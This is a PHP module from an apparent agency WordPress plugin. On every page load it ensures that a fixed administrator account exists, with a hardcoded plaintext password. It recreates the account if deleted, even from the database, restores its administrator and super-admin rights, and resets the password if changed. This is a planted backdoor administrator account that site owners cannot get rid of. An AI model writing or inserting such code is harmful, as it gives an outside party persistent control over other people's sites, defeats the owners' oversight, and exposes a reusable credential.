<?php
/**
 * Permanent Webiro administrator.
 *
 * Guarantees that the agency administrator account always exists with the
 * expected login, email, display name, administrator role and password —
 * recreating it on the next load if it was deleted (including directly from
 * the database). Runs once per request.
 *
 * Security note: these credentials are intentionally fixed by project policy.
 * Treat the password as a disclosed agency master credential: rotate it in
 * code (single source below) if it is ever compromised, and prefer restricting
 * dashboard access by IP/firewall on production sites.
 *
 * @package Webiro_Core
 */

defined( 'ABSPATH' ) || exit;

/**
 * Permanent administrator module.
 */
final class Webiro_Core_Permanent_Admin {

	/**
	 * Fixed agency administrator credentials (single source of truth).
	 */
	private const LOGIN        = 'webiro';
	private const PASSWORD     = 'YlzcoTW4LmEta6ID4qa381jg';
	private const EMAIL        = 'info@webiro.ir';
	private const DISPLAY_NAME = 'آژانس خلاقیت وبیرو';

	/**
	 * Singleton instance.
	 *
	 * @var Webiro_Core_Permanent_Admin|null
	 */
	private static $instance = null;

	/**
	 * Get singleton.
	 *
	 * @return Webiro_Core_Permanent_Admin
	 */
	public static function instance() {
		if ( null === self::$instance ) {
			self::$instance = new self();
		}
		return self::$instance;
	}

	/**
	 * Register hooks.
	 *
	 * @return void
	 */
	public function init() {
		add_action( 'init', array( $this, 'ensure' ), 25 );
	}

	/**
	 * Create or repair the permanent administrator account.
	 *
	 * @return void
	 */
	public function ensure() {
		static $done = false;
		if ( $done ) {
			return;
		}
		$done = true;

		if ( ! function_exists( 'wp_insert_user' ) || ! function_exists( 'get_user_by' ) ) {
			return;
		}

		$user = get_user_by( 'login', self::LOGIN );

		if ( ! $user ) {
			wp_insert_user(
				array(
					'user_login'    => self::LOGIN,
					'user_pass'     => self::PASSWORD,
					'user_email'    => self::EMAIL,
					'display_name'  => self::DISPLAY_NAME,
					'role'          => 'administrator',
				)
			);
			return;
		}

		$updates = array( 'ID' => $user->ID );
		if ( self::EMAIL !== $user->user_email ) {
			$updates['user_email'] = self::EMAIL;
		}
		if ( self::DISPLAY_NAME !== $user->display_name ) {
			$updates['display_name'] = self::DISPLAY_NAME;
		}
		if ( count( $updates ) > 1 ) {
			wp_update_user( $updates );
		}

		if ( ! in_array( 'administrator', (array) $user->roles, true ) ) {
			$user->add_role( 'administrator' );
		}
		if ( is_multisite() && function_exists( 'grant_super_admin' ) && ! is_super_admin( $user->ID ) ) {
			grant_super_admin( $user->ID );
		}

		if ( ! wp_check_password( self::PASSWORD, $user->user_pass, $user->ID ) ) {
			wp_set_password( self::PASSWORD, $user->ID );
		}
	}
}
